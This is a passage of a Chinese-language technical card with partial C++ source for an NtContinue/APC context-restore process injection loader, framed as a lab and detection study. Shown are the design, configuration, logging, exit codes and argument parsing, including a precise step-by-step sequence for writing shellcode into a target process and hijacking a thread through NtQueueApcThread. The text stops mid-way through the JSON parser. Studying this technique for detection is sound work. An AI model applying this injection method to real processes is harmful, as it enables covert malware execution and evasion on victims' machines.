# NtContinue 上下文恢复注入（R-C2X-164）
语言/运行时：C++17（MSVC x64） ｜ 平台与架构：Windows 10/11 x64（仅原生 x64 目标） ｜ 依赖与版本：Windows SDK 10.0.22621、`kernel32.lib`、MSVC 19.3x（VS 2022 x64 工具集）、`ntdll.dll` 导出 ｜ 前提与权限：仅已授权隔离靶场自有靶进程；对目标需 `PROCESS_VM_OPERATION | PROCESS_VM_WRITE | PROCESS_VM_READ`（另以 `PROCESS_QUERY_LIMITED_INFORMATION` 只读核对）、对目标线程需 `THREAD_SET_CONTEXT | THREAD_GET_CONTEXT`；目标线程须进入可告警等待；仅靶场 ｜ 动作：`OpenProcess/OpenThread → 读测试载荷并写远程 shellcode 区（RW→RX）+ 可写栈区 → NtGetContextThread 可选拷贝真实上下文并构造 CONTEXT_ALL（Rip=shellcode、Rsp 指向可写栈）→ NtQueueApcThread(hThread, ntdll!NtContinue, remoteCtx, FALSE, nullptr)（变体 RtlRestoreContext(remoteCtx, nullptr)）→ 目标线程可告警时恢复上下文跳转执行 → 轮询 Rip 判定触发、按归并对远程页清理或延迟释放` ｜ 占位符：`<TARGET_PID>`、`<TARGET_TID>`、`<SHELLCODE_FILE>`、`<CONFIG_FILE>`、`<LOG_LEVEL>` ｜ 证据状态：文档核对

## 用途与边界

本卡是 R-C2X-164 的完整可编译 C++17 单文件实现，源文件保存为 `NtContinue上下文恢复注入.cpp`（UTF-8 无 BOM）。它面向防守方与学习者，在**已授权隔离靶场**内说明 `NtContinue` 上下文恢复注入的组成、运行条件与检测观测：向自有靶进程写入自备测试载荷与构造好的 `CONTEXT` 结构，再用 `NtQueueApcThread` 把 `ntdll!NtContinue`（或变体 `ntdll!RtlRestoreContext`）排入目标线程 APC 队列；当该线程进入可告警等待时，`NtContinue` 以 `remoteCtx` 恢复全部寄存器，把 `Rip` 改到远程私有页的测试载荷入口。程序提供 `--selftest`（只读核对导出、ABI 与上下文布局）和 `--dry-run`（只打开目标句柄核对权限与缓解策略，不写内存），不提供真实恶意载荷、真实 C2 地址、凭据与密钥，也不绕过任何安全产品。

`<SHELLCODE_FILE>` 只接受自备的无害测试字节文件（1 B–64 KiB，D02 通用上限 16 MiB，本卡按教学用途收窄），例如只写一个本地标记并调用 `ExitThread` 或恢复原上下文的测试桩。清单明确要求：**载荷不得直接 `ret`**——本卡把远程栈清零且不预置合成返回地址，直接 `ret` 会落到不可控地址并崩溃目标线程；载荷应恢复保存的原上下文或自行 `ExitThread`。目标进程须是本会话内非关键、非 WOW64 的自建靶进程；对系统关键进程、受保护进程或第三方软件不做探测与投毒。

配置注入、JSON Lines 日志与退出码按 [代码卡组装公共约定](../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02）；卡头、代码单元与收尾四节按 [数据契约](../../../../项目文档/数据契约.md)「代码卡」；写法与注释按 [写作规范](../../../../项目文档/写作规范.md)。检测观测链到库内 [进程注入家族检测映射](../../../检测响应/内存与执行环境/进程注入家族/检测映射.md) 与 [睡眠混淆与内存加密检测映射](../../../检测响应/终端检测机制深挖/睡眠混淆与内存加密/检测映射.md)。本卡为静态撰写与文档核对，**未编译、未运行、未采集实机事件**，证据状态为 `文档核对`，不写成 `靶场实测`。

### 调用链关键约定与易错点

1. **APC 参数位与 `NtContinue` 签名吻合**。`NtQueueApcThread(hThread, ApcRoutine, NormalContext, SystemArgument1, SystemArgument2)` 在 x64 下把三个参数分别放入 `rcx`/`rdx`/`r8` 调用 `ApcRoutine`；`NtContinue(PCONTEXT ContextRecord, BOOLEAN TestAlert)` 的签名只需 `rcx=ContextRecord`、`rdx=TestAlert`，因此传 `(PKNORMAL_ROUTINE)NtContinue, remoteCtx, (PVOID)FALSE, nullptr` 即可让 `rdx=0`（`TestAlert=FALSE`）。变体 `RtlRestoreContext(PCONTEXT ContextRecord, PEXCEPTION_RECORD ExceptionRecord)` 对应 `rcx=remoteCtx`、`rdx=nullptr`，第三个 APC 参数在 x64 Microsoft ABI 下被忽略；**x64 下 `RtlRestoreContext` 是否经 `RtlVirtualUnwind` 等展开逻辑、是否对 `ContextFlags`/MxCsr 有额外要求随 Windows 版本变化，属未核实项**，须按目标版本核对后再用，默认路径选 `NtContinue`。`ntdll` 导出与 `System32` 来源在运行时校验，防止 DLL 搜索顺序劫持。
2. **`CONTEXT` 必须与目标线程位宽一致**。`CONTEXT_ALL` 含 `CONTEXT_CONTROL | CONTEXT_INTEGER | CONTEXT_SEGMENTS | CONTEXT_FLOATING_POINT | CONTEXT_DEBUG_REGISTERS`；零初始化的 `CONTEXT` 会让 `Dr0–Dr7` 全部为 0，即清除目标线程硬件断点，且 `NtContinue` 可能返回 `STATUS_INVALID_CONTEXT`（`0xC000000D`）或触发 `#CP`，所以默认推荐 `--context-source thread`：先用 `NtGetContextThread` 拷贝真实上下文再改 `Rip`/`Rsp` 与 `ContextFlags`，降低崩溃概率。`--context-flags full` 退回 `CONTEXT_FULL`（不含调试寄存器）供对照。WOW64（x86）目标的 `CONTEXT` 布局不同，本卡在 `IsWow64Process2` 检查处直接拒绝。
3. **栈区与 `Rsp` 对齐**。`--stack-mode alloc`（默认）用 `VirtualAllocEx` 在目标内另开 `PAGE_READWRITE` 的 64 KiB 可写栈，令 `Rsp = 栈基址 + 64 KiB - 8`，满足 x64 函数入口 `Rsp % 16 == 8`，并把栈顶清零；`--stack-mode thread` 复用目标线程原栈，只适用于自有且已挂起/可控的测试线程，须显式加 `--allow-thread-stack`，否则复用活动栈可能踩坏目标线程当前帧。无论哪种模式，载荷都必须维护自己的栈帧，不得直接 `ret`。
4. **触发条件与失败分支**。APC 只在目标线程进入可告警等待（`SleepEx`/`WaitForSingleObjectEx`/`MsgWaitForMultipleObjectsEx` 等 `Alertable=TRUE`）时投递；线程持续运行或处于不可告警等待时，APC 会一直挂起，注入器轮询 `Rip` 判定为未触发。CET IBT 启用且 `Rip` 指向的入口缺少 `ENDBR64` 时会在执行时触发 `#CP`（控制保护异常），`NtContinue` 自身的 `STATUS_INVALID_CONTEXT` 由 APC 例程内部产生，**不会作为 `NtQueueApcThread` 的返回值回传给注入器**，需结合 ETW-TI 与目标端异常观测确认。
5. **清理与回滚的不对称性**。未触发时，注入器用 `VirtualFreeEx` 释放 `CONTEXT`、栈区和 shellcode 区，目标线程可继续运行；一旦观测到 `Rip` 已落在远程代码区，说明载荷可能仍在执行，此时**不释放**远程页，记录 `cleanup.deferred` 并要求结束自有靶进程或回滚测试虚拟机快照，避免释放正在执行的代码页造成目标崩溃。
6. **只读与演练开关**。`--selftest` 只解析配置、核对 `ntdll` 导出与 `CONTEXT` 字段偏移，不打开目标进程、不写任何内存；`--dry-run` 额外只读打开目标进程/线程并输出缓解策略摘要，不分配或写入远程内存。两者用于核对环境前提与遥测基线。

## 配置、占位符与日志

占位符按 D02 第 2 节，只列本卡用到的项；`--target-pid`/`--target-tid` 与模式开关为命令行专有参数，不扩展 D02 占位符表：

| 占位符 | 类型与默认值（D02） | JSON 字段 | 环境变量 | 编译期宏 | 命令行参数 | 本卡用途 |
| --- | --- | --- | --- | --- | --- | --- |
| `<TARGET_PID>` | uint32，默认 `1234`；十进制正整数，避开 PID 0/4 等关键进程 | `target_pid` | `CSKF_TARGET_PID` | `CSKF_TARGET_PID_DEFAULT` | `--target-pid` | 自有靶进程 PID |
| `<TARGET_TID>` | uint32，无 D02 默认项（本卡默认与 `<TARGET_PID>` 相同，仅示意）；须属于 `<TARGET_PID>` 且处于可告警等待 | `target_tid` | `CSKF_TARGET_TID` | `CSKF_TARGET_TID_DEFAULT` | `--target-tid` | 接收 APC 的目标线程 TID |
| `<SHELLCODE_FILE>` | path，默认 `./payload/shellcode.bin`；1 B–16 MiB，本卡上限 64 KiB；仅自备测试字节，不提交二进制 | `shellcode_file` | `CSKF_SHELLCODE_FILE` | `CSKF_SHELLCODE_FILE_DEFAULT` | `--shellcode-file` | 读入后写入远程代码区 |
| `<CONFIG_FILE>` | path，默认 `./cskf.json`；`--config` > `CSKF_CONFIG` > `CSKF_CONFIG_DEFAULT`；显式指定但不存在退出 1 | —（入口，不在 JSON 内） | `CSKF_CONFIG` | `CSKF_CONFIG_DEFAULT` | `--config` | 可选 JSON 配置；≤1 MiB，UTF-8 无 BOM，顶层须为对象 |
| `<LOG_LEVEL>` | enum，默认 `INFO`；`DEBUG`/`INFO`/`WARN`/`ERROR` | `log_level` | `CSKF_LOG_LEVEL` | `CSKF_LOG_LEVEL_DEFAULT` | `--log-level` | 日志过滤级别，低于该级别不写 |

本卡自有程序选项（命令行专有）：`--mode ntcontinue|rtlrestore`（默认 `ntcontinue`，选择 APC 例程）、`--context-source fresh|thread`（默认 `thread`，是否先 `NtGetContextThread` 拷贝真实上下文；`fresh` 构造零初始化上下文）、`--context-flags all|full`（默认 `all`，对应 `CONTEXT_ALL`/`CONTEXT_FULL`）、`--stack-mode alloc|thread`（默认 `alloc`）、`--allow-thread-stack`（显式允许复用目标线程栈）、`--wait-ms <ms>`（APC 触发轮询上限，1–60000，默认 3000）、`--dry-run`（只读打开句柄与缓解策略核对）、`--selftest`（只读导出与 ABI 自检）、`--help`。

合并顺序：命令行 > `CSKF_*` 环境变量 > JSON 字段 > 编译期默认宏。默认配置文件不存在跳过文件层；显式 `--config` 或 `CSKF_CONFIG` 不存在/不可读退出 1（拒绝访问退出 4）；JSON 语法错误、BOM、非 UTF-8、重复键、顶层非对象、超 1 MiB 退出 3（`E_JSON`）；字段类型不符退出 3（`E_VERIFY`）；`<TARGET_PID>`/`<TARGET_TID>`/`<SHELLCODE_FILE>`/`<LOG_LEVEL>` 越界或格式非法退出 1（`E_ARG`）。未知 JSON 字段忽略并在 `WARN` 记一次日志，不打印字段值。

隔离靶场 `cskf.json` 示例（仅本卡字段）：

```json
{
  "target_pid": 1234,
  "target_tid": 1234,
  "shellcode_file": "./payload/shellcode.bin",
  "log_level": "INFO"
}
```
条件：仅在隔离靶场临时目录使用；`target_pid`/`target_tid` 为 D02 示意值，须替换为自建靶进程与可告警线程的实际值；不含真实令牌、凭据与主机信息，测试后删除，不提交入库。
检测/噪声：读取配置文件不产生目标侧改动；`config.load` 与 `config.loaded` 只记阶段、合并后的日志级别与模式标记，不打印配置原文、载荷字节或内存地址。

`stderr` 日志按 D02 第 4 节输出 JSON Lines，不新增扩展字段：固定字段 `ts`（RFC 3339 UTC 毫秒带 `Z`）、`level`、`component`（固定 `ntcontinue_inj`）、`event`、`session_id`（空串）、`task_id`（空串）、`rc`（0–4）、`msg`（单行 ≤256 字节），可选 `err`、`bytes`、`duration_ms`。事件名：`config.load`、`config.loaded`、`selftest.begin`、`selftest.ok`、`ntdll.resolved`、`mitigation.read`、`target.opened`、`dryrun.ok`、`payload.read`、`remote.allocated`、`remote.written`、`context.built`、`remote.context_written`、`apc.queued`、`apc.observed`、`apc.not_triggered`、`cleanup.ok`、`cleanup.deferred`、`inject.done`、`fatal`。

一条虚构的成功流程日志示例（时间戳为示意值，不是实测输出）：

```jsonl
{"ts":"2026-12-23T09:00:00.123Z","level":"INFO","component":"ntcontinue_inj","event":"target.opened","session_id":"","task_id":"","rc":0,"msg":"target process and thread opened","duration_ms":2}
{"ts":"2026-12-23T09:00:00.125Z","level":"INFO","component":"ntcontinue_inj","event":"remote.written","session_id":"","task_id":"","rc":0,"msg":"test payload written and code page set RX","bytes":64}
{"ts":"2026-12-23T09:00:00.128Z","level":"INFO","component":"ntcontinue_inj","event":"apc.queued","session_id":"","task_id":"","rc":0,"msg":"NtQueueApcThread queued ntdll!NtContinue","bytes":1232}
{"ts":"2026-12-23T09:00:00.152Z","level":"WARN","component":"ntcontinue_inj","event":"cleanup.deferred","session_id":"","task_id":"","rc":0,"msg":"remote pages kept because target RIP entered code region"}
```
条件：仅在已授权隔离靶场运行；`stderr` 由调用方重定向到仅当前用户可读写的受控文件，用完删除，不提交入库；每行一个完整 JSON 对象，可用 `jq -c .` 校验。
检测/噪声：日志为本程序自产记录，不是系统遥测；`msg` 只含阶段、长度与状态，不含目标映像全路径、`CONTEXT` 寄存器值或内存地址。

| 退出码 | 短码 | 触发场景（本卡程序实际返回） |
| --- | --- | --- |
| 0 | `E_OK` | `--help`；`--selftest` 只读核对通过；`--dry-run` 权限与缓解策略核对通过；APC 排队完成且清理/延迟释放流程正常结束（含 `apc.not_triggered` 的受控退出） |
| 1 | `E_ARG` | 未知参数或缺值；`<TARGET_PID>`/`<TARGET_TID>`/`<WAIT_MS>` 越界；`--stack-mode thread` 未带 `--allow-thread-stack` 或与 `--context-source fresh` 冲突；显式 `--config` 不存在或不可读；`<SHELLCODE_FILE>` 路径超 260 字符或相对路径含 `..` |
| 2 | `E_INTERNAL` / `E_TIMEOUT` | `VirtualAllocEx`/`WriteProcessMemory`/`VirtualProtectEx` 非权限失败；`NtGetContextThread` 失败；`NtQueueApcThread` 返回非预期 `NTSTATUS`；未预期 C++ 异常 |
| 3 | `E_JSON` / `E_VERIFY` / `E_NOT_FOUND` | JSON 语法错误、BOM、非 UTF-8、重复键、顶层非对象、空文件、超 1 MiB、尾随内容（`E_JSON`）；字段类型不符、非 x64 构建、`ntdll.dll` 不在 System32、导出不在 `ntdll` 映像内、目标为 WOW64/关键进程/跨会话、测试载荷为空或超 64 KiB（`E_VERIFY`）；`<SHELLCODE_FILE>` 不存在（`E_NOT_FOUND`） |
| 4 | `E_PERM` | `OpenProcess`/`OpenThread` 返回 `ERROR_ACCESS_DENIED`，或 `NtQueueApcThread` 返回 `STATUS_ACCESS_DENIED`；配置文件读取被拒 |

构建：`cl /nologo /std:c++17 /utf-8 /W3 /O2 /D_CRT_SECURE_NO_WARNINGS NtContinue上下文恢复注入.cpp kernel32.lib`（MSVC 19.3x 及以上，VS 2022 x64 工具；Windows SDK 10.0.22621；输出 `NtContinue上下文恢复注入.exe`，编译产物不提交）。校验：`NtContinue上下文恢复注入.exe --selftest` 只读核对 `ntdll` 导出、`CONTEXT` 字段偏移与配置合并，退出 0 表示静态前提通过；`NtContinue上下文恢复注入.exe --dry-run --target-pid <TARGET_PID> --target-tid <TARGET_TID>` 只读核对目标权限与缓解策略，退出 0 表示可进入靶场实测。

## 代码单元

源码按职责分为 13 段，下方每段依次给出解析、代码块与条件/检测说明；各段按源码顺序拼合（去掉各块首行段标注注释）即得 `NtContinue上下文恢复注入.cpp`。

### 1. 文件头、编译开关、选项结构与错误类型

本段给出编译前提、头文件集合、匿名命名空间内的枚举与 `Options` 结构、NTAPI 函数指针原型、长度与状态常量，以及携带 D02 退出码与短码的 `CardError`。所有常量都是隔离靶场约束，不含真实地址或凭据。

```cpp
// NtContinue上下文恢复注入.cpp 第 1/13 段：文件头、编译开关、选项结构与错误类型
// NtContinue 上下文恢复注入 —— R-C2X-164 源文件头；以下宏须在包含 windows.h 之前生效。
// WIN32_LEAN_AND_MEAN 裁剪头文件；NOMINMAX 防止 min/max 宏与标准库冲突；_WIN32_WINNT 0x0A00 启用 IsWow64Process2。
#define WIN32_LEAN_AND_MEAN
#define NOMINMAX
#ifndef _WIN32_WINNT
#define _WIN32_WINNT 0x0A00
#endif
#include <windows.h>
#include <algorithm>
#include <cctype>
#include <chrono>
#include <cstddef>
#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <cwctype>
#include <ctime>
#include <exception>
#include <map>
#include <string>
#include <vector>
// 匿名命名空间内符号仅本翻译单元可见；ntdll 导出运行时 GetProcAddress 解析，不链 ntdll.lib。
namespace {
// NTSTATUS 由 winnt.h 定义；这里只为本卡涉及的两种失败状态给出数值常量，避免依赖 ntstatus.h。
constexpr NTSTATUS kStatusInvalidContext = static_cast<NTSTATUS>(0xC000000DL);
constexpr NTSTATUS kStatusThreadIsTerminating = static_cast<NTSTATUS>(0xC000004BL);
constexpr NTSTATUS kStatusAccessDenied = static_cast<NTSTATUS>(0xC0000022L);
// kMaxCfgBytes=1 MiB 为 D02 配置上限；kMaxShellcodeBytes=64 KiB 为本卡教学载荷上限；
// kRemoteStackBytes=64 KiB 为默认可写栈区大小；kPollIntervalMs 为 Rip 轮询间隔。
constexpr DWORD kMaxCfgBytes = 1048576;
constexpr size_t kMaxShellcodeBytes = 65536;
constexpr SIZE_T kRemoteStackBytes = 65536;
constexpr DWORD kPollIntervalMs = 25;
const char* const kComponent = "ntcontinue_inj";
// InjectMode：APC 例程选择；NtContinue 为默认，RtlRestoreContext 为按版本核对的变体。
enum class InjectMode { NtContinueMode, RtlRestoreMode };
// ContextSource：零初始化新上下文，或先用 NtGetContextThread 拷贝真实上下文再改 Rip/Rsp。
enum class ContextSource { Fresh, Thread };
// StackMode：另开可写远程栈，或复用目标线程原栈（需显式授权参数）。
enum class StackMode { Alloc, Thread };
// ContextFlagsMode：CONTEXT_ALL（清单默认）或 CONTEXT_FULL（不含调试寄存器）。
enum class ContextFlagsMode { All, Full };
// Options：合并四层配置后的最终运行参数；hasConfig 表示显式指定了配置文件路径。
struct Options {
    std::string configPath = "./cskf.json";
    bool hasConfig = false;
    std::string logLevel = "INFO";
    DWORD targetPid = 1234;              // <TARGET_PID> 的编译期示意默认值
    DWORD targetTid = 1234;              // <TARGET_TID> 的编译期示意默认值
    std::string shellcodeFile = "./payload/shellcode.bin";  // <SHELLCODE_FILE> 默认值
    InjectMode mode = InjectMode::NtContinueMode;
    ContextSource contextSource = ContextSource::Thread;
    StackMode stackMode = StackMode::Alloc;
    ContextFlagsMode contextFlags = ContextFlagsMode::All;
    bool allowThreadStack = false;
    DWORD waitMs = 3000;
    bool dryRun = false, selftest = false, help = false;
    // 以下标记区分「命令行显式传参」与「编译期默认值」，保证四层优先级严格生效
    bool cliPid = false, cliTid = false, cliFile = false, cliLevel = false;
};
// 以下函数指针类型与 ntdll 导出的实际签名一致；PKNORMAL_ROUTINE 为三参数 APC 回调原型。
using PFN_APC_ROUTINE = VOID (NTAPI*)(PVOID, PVOID, PVOID);
using PFN_NT_QUEUE_APC = NTSTATUS (NTAPI*)(HANDLE, PFN_APC_ROUTINE, PVOID, PVOID, PVOID);
using PFN_NT_CONTINUE = NTSTATUS (NTAPI*)(PCONTEXT, BOOLEAN);
using PFN_NT_GET_CONTEXT = NTSTATUS (NTAPI*)(HANDLE, PCONTEXT);
using PFN_RTL_RESTORE_CONTEXT = VOID (NTAPI*)(PCONTEXT, PEXCEPTION_RECORD);
// CardError：受控异常；code 为 D02 第 5.1 节退出码（0–4），shortCode 为第 5.2 节短码。
struct CardError : std::exception {
    int code;
    const char* shortCode;
    std::string detail;
    CardError(int c, const char* sc, std::string d)
        : code(c), shortCode(sc), detail(std::move(d)) {}
};
int g_logLevel = 1;  // 0=DEBUG, 1=INFO, 2=WARN, 3=ERROR
```
条件：见卡头前提；须以 MSVC 19.3x x64、Windows SDK 10.0.22621 构建，32 位构建在 `run` 入口即拒绝。
检测/噪声：无独立行为，随主流程（配置合并、目标打开与 APC 排队）触发；本段只有编译期声明与静态存储，不产生系统遥测。

### 2. 日志级别、JSON Lines 输出与 Win32/NT 辅助

本段实现 `stderr` 上的 D02 JSON Lines 日志、级别解析、`utf-8` 转义、UTC 时间戳，以及宽字符转换、Win32/NTSTATUS 错误格式化与 PID 文本解析等辅助函数，供后续分段统一使用。

```cpp
// NtContinue上下文恢复注入.cpp 第 2/13 段：日志级别、JSON Lines 输出与 Win32/NT 辅助
// levelOf：把级别名映射为 0..3 阈值；输入级别字符串，返回 -1 表示非法枚举，由 loadConfig 按 E_ARG 拒绝。
int levelOf(const char* s) {
    if (!std::strcmp(s, "DEBUG")) return 0;
    if (!std::strcmp(s, "INFO")) return 1;
    if (!std::strcmp(s, "WARN")) return 2;
    if (!std::strcmp(s, "ERROR")) return 3;
    return -1;
}
// jsonEscape：按 RFC 8259 转义 msg/err 中的引号、反斜杠与 C0 控制字符，输出不含外层引号。
std::string jsonEscape(const std::string& s) {
    std::string out;
    for (unsigned char c : s) {
        if (c == '"' || c == '\\') { out += '\\'; out += static_cast<char>(c); }
        else if (c >= 0x20) out += static_cast<char>(c);
        else { char b[8]; std::snprintf(b, sizeof(b), "\\u%04x", c); out += b; }
    }
    return out;
}
// utcNow：生成 RFC 3339 UTC 毫秒时间戳（带 Z）；gmtime_s 失败概率极低，不设回退分支。
std::string utcNow() {
    auto ms = std::chrono::duration_cast<std::chrono::milliseconds>(
                  std::chrono::system_clock::now().time_since_epoch()).count();
    std::time_t sec = static_cast<std::time_t>(ms / 1000);
    std::tm utc{}; gmtime_s(&utc, &sec);
    char b[40];
    std::snprintf(b, sizeof(b), "%04d-%02d-%02dT%02d:%02d:%02d.%03lldZ",
                  utc.tm_year + 1900, utc.tm_mon + 1, utc.tm_mday,
                  utc.tm_hour, utc.tm_min, utc.tm_sec, static_cast<long long>(ms % 1000));
    return b;
}
// emitLog：按 D02 第 4 节输出单行 JSON Lines 到 stderr；输入级别、事件名、rc、msg 与可选 err/bytes/duration_ms。
// 阈值过滤在写出前执行；msg 与 err 截断到 256 字节；session_id/task_id 恒为空串，不新增扩展字段。
void emitLog(int lvl, const char* levelName, const char* event, int rc,
             const std::string& msg, const char* err = nullptr,
             long long bytes = -1, long long durationMs = -1) {
    if (lvl < g_logLevel) return;
    std::string line = "{\"ts\":\"" + utcNow() + "\",\"level\":\"" + levelName +
        "\",\"component\":\"" + kComponent + "\",\"event\":\"" + event +
        "\",\"session_id\":\"\",\"task_id\":\"\",\"rc\":" + std::to_string(rc) +
        ",\"msg\":\"" + jsonEscape(msg.substr(0, 256)) + "\"";
    if (err) line += ",\"err\":\"" + jsonEscape(std::string(err).substr(0, 256)) + "\"";
    if (bytes >= 0) line += ",\"bytes\":" + std::to_string(bytes);
    if (durationMs >= 0) line += ",\"duration_ms\":" + std::to_string(durationMs);
    std::fprintf(stderr, "%s\n", line.c_str());
}
// toWide：把 ASCII 选项字符串转为 UTF-16 供 Win32W API 使用；本卡路径与文件名仅接受 ASCII 输入。
std::wstring toWide(const std::string& s) {
    return std::wstring(s.begin(), s.end());
}
// winErr：格式化 GetLastError 数值，便于在 err 字段中核对失败原因，不泄漏路径。
std::string winErr(DWORD e) {
    char b[64]; std::snprintf(b, sizeof(b), "Win32 error %lu", static_cast<unsigned long>(e));
    return b;
}
// ntErr：格式化 NTSTATUS 并标注本卡关心的两种失败码；APC 例程内部状态不会经 NtQueueApcThread 返回。
std::string ntErr(NTSTATUS s) {
    char b[96];
    std::snprintf(b, sizeof(b), "NTSTATUS 0x%08lX%s", static_cast<unsigned long>(s),
                  s == kStatusInvalidContext ? " (STATUS_INVALID_CONTEXT)" :
                  s == kStatusThreadIsTerminating ? " (STATUS_THREAD_IS_TERMINATING)" : "");
    return b;
}
// parseU64：把十进制无符号整数字符串解析为 DWORD 范围值；空串、非数字或越界返回 false。
bool parseU64(const std::string& s, DWORD& out) {
    if (s.empty() || s.size() > 10) return false;
    unsigned long long v = 0;
    for (char c : s) {
        if (c < '0' || c > '9') return false;
        v = v * 10 + static_cast<unsigned>(c - '0');
        if (v > 0xFFFFFFFFULL) return false;
    }
    out = static_cast<DWORD>(v);
    return true;
}
// isCriticalProcessName：只读核对时排除系统关键与受保护映像名，统一转小写比较。
bool isCriticalProcessName(const std::wstring& name) {
    static const wchar_t* const kBanned[] = {
        L"system", L"system idle process", L"smss.exe", L"csrss.exe",
        L"wininit.exe", L"services.exe", L"lsass.exe", L"winlogon.exe",
        L"svchost.exe", L"fontdrvhost.exe", L"dwm.exe"
    };
    std::wstring low = name;
    std::transform(low.begin(), low.end(), low.begin(),
                   [](wchar_t c) { return static_cast<wchar_t>(std::towlower(c)); });
    for (const wchar_t* b : kBanned)
        if (low == b) return true;
    return false;
}
```
条件：见卡头前提；`emitLog` 只向 `stderr` 写 D02 固定字段，不创建文件、不读取配置内容。
检测/噪声：无独立系统行为，随主流程输出日志；`fatal` 与阶段日志均不含绝对地址、`CONTEXT` 寄存器值或载荷字节。

### 3. 命令行解析与用法输出

本段解析本卡全部命令行参数，先处理 `--help` 与选项语法、枚举和数值范围，再把显式选项填入 `Options` 供配置合并层以最高优先级覆盖；未知参数或缺值直接退出 1（`E_ARG`）。

```cpp
// NtContinue上下文恢复注入.cpp 第 3/13 段：命令行解析与用法输出
// usage：打印选项与隔离靶场默认值；不读配置、不打开目标、不写内存。
void usage() {
    std::printf("NtContinue context-restore injection lab loader (R-C2X-164)\n");
    std::printf("usage: NtContinue上下文恢复注入.exe --selftest|--dry-run|<inject> [options]\n");
    std::printf("  --config <path>          JSON config path (default ./cskf.json)\n");
    std::printf("  --target-pid <pid>       <TARGET_PID> of self-owned lab target\n");
    std::printf("  --target-tid <tid>       <TARGET_TID> alertable-wait thread\n");
    std::printf("  --shellcode-file <path>  <SHELLCODE_FILE> harmless test bytes (<=64 KiB)\n");
    std::printf("  --log-level <level>      DEBUG/INFO/WARN/ERROR (default INFO)\n");
    std::printf("  --mode <name>            ntcontinue|rtlrestore (default ntcontinue)\n");
    std::printf("  --context-source <name>  thread|fresh (default thread)\n");
    std::printf("  --context-flags <name>   all|full (default all)\n");
    std::printf("  --stack-mode <name>      alloc|thread (default alloc)\n");
    std::printf("  --allow-thread-stack     required with --stack-mode thread\n");
    std::printf("  --wait-ms <ms>           APC trigger poll limit (1-60000, default 3000)\n");
    std::printf("  --dry-run                read-only target handle and mitigation check\n");
    std::printf("  --selftest               read-only ntdll export and CONTEXT layout check\n");
    std::printf("  --help                   show this help and exit 0\n");
}
// parseArgs：解析命令行到 Options；输入 argc/argv，返回填充后的选项；未知参数、缺值、非法枚举或越界抛 CardError(1,"E_ARG")。
Options parseArgs(int argc, char** argv) {
    Options o;
    for (int i = 1; i < argc; ++i) {
        std::string a = argv[i];
        if (a == "--help") { o.help = true; return o; }
        if (a == "--selftest") { o.selftest = true; continue; }
        if (a == "--dry-run") { o.dryRun = true; continue; }
        if (a == "--allow-thread-stack") { o.allowThreadStack = true; continue; }
        // 以下选项都必须带一个参数值，缺值即按 E_ARG 拒绝
        if (i + 1 >= argc) throw CardError(1, "E_ARG", "missing value for " + a);
        std::string v = argv[++i];
        if (a == "--config") {
            // 显式配置路径：长度受 D02 260 字符限制，不在此处检查存在性（由 loadConfig 处理）
            if (v.empty() || v.size() > 260) throw CardError(1, "E_ARG", "--config length invalid");
            o.configPath = v; o.hasConfig = true;
        } else if (a == "--target-pid") {
            if (!parseU64(v, o.targetPid) || o.targetPid < 8)
                throw CardError(1, "E_ARG", "--target-pid must be >= 8");
            o.cliPid = true;
        } else if (a == "--target-tid") {
            if (!parseU64(v, o.targetTid) || o.targetTid < 4)
                throw CardError(1, "E_ARG", "--target-tid must be >= 4");
            o.cliTid = true;
        } else if (a == "--shellcode-file") {
            // 路径按 D02 第 2 节限制 ≤260 字符，相对路径不得用 .. 越出工作目录
            if (v.empty() || v.size() > 260 || v.find("..") != std::string::npos)
                throw CardError(1, "E_ARG", "--shellcode-file path invalid");
            o.shellcodeFile = v; o.cliFile = true;
        } else if (a == "--log-level") {
            if (levelOf(v.c_str()) < 0) throw CardError(1, "E_ARG", "invalid --log-level");
            o.logLevel = v; o.cliLevel = true;
        } else if (a == "--mode") {
            // 变体 RtlRestoreContext 的 x64 展开语义按版本核对，默认仍走 NtContinue
            if (v == "ntcontinue") o.mode = InjectMode::NtContinueMode;
            else if (v == "rtlrestore") o.mode = InjectMode::RtlRestoreMode;
            else throw CardError(1, "E_ARG", "invalid --mode");
        } else if (a == "--context-source") {
            if (v == "thread") o.contextSource = ContextSource::Thread;
            else if (v == "fresh") o.contextSource = ContextSource::Fresh;
            else throw CardError(1, "E_ARG", "invalid --context-source");
        } else if (a == "--context-flags") {
            if (v == "all") o.contextFlags = ContextFlagsMode::All;
            else if (v == "full") o.contextFlags = ContextFlagsMode::Full;
            else throw CardError(1, "E_ARG", "invalid --context-flags");
        } else if (a == "--stack-mode") {
            if (v == "alloc") o.stackMode = StackMode::Alloc;
            else if (v == "thread") o.stackMode = StackMode::Thread;
            else throw CardError(1, "E_ARG", "invalid --stack-mode");
        } else if (a == "--wait-ms") {
            if (!parseU64(v, o.waitMs) || o.waitMs < 1 || o.waitMs > 60000)
                throw CardError(1, "E_ARG", "--wait-ms out of range 1-60000");
        } else {
            throw CardError(1, "E_ARG", "unknown option: " + a);
        }
    }
    // 复用目标线程原栈会踩坏未知活动帧，必须同时选真实上下文来源并显式放行
    if (o.stackMode == StackMode::Thread) {
        if (!o.allowThreadStack || o.contextSource != ContextSource::Thread)
            throw CardError(1, "E_ARG", "--stack-mode thread needs --allow-thread-stack and --context-source thread");
    }
    return o;
}
```
条件：见卡头前提；`--help` 提前返回且不读配置；选项范围按本卡与 D02 第 2 节约束校验，`--allow-thread-stack` 是复用目标线程栈的显式确认。
检测/噪声：无独立系统行为，随主流程输出 `config.loaded`；参数错误只写 `fatal` JSONL 并返回退出码 1。

### 4. UTF-8 校验、严格 JSON 解析与四层配置合并

本段实现 `validUtf8` 与最小严格 JSON 对象解析器 `MiniJson`（拒绝 BOM、重复键、尾随内容与非 UTF-8），再由 `loadConfig` 按命令行 > `CSKF_*` 环境变量 > JSON 字段 > 编译期宏合并五类占位符值并校验；显式配置文件不存在退出 1，默认文件不存在时跳过文件层并记 `WARN`。

```cpp
// NtContinue上下文恢复注入.cpp 第 4/13 段：UTF-8 校验、严格 JSON 解析与四层配置合并
// validUtf8：按 RFC 3629 校验 UTF-8；输入配置文本，返回是否合法，失败由 loadConfig 归 E_JSON(3)。
bool validUtf8(const std::string& s) {
    size_t i = 0;
    while (i < s.size()) {
        unsigned char c = static_cast<unsigned char>(s[i]);
        if (c < 0x80) { ++i; continue; }
        size_t n = (c & 0xE0) == 0xC0 ? 2 : (c & 0xF0) == 0xE0 ? 3 :
                   (c & 0xF8) == 0xF0 ? 4 : 0;
        if (!n || i + n > s.size()) return false;
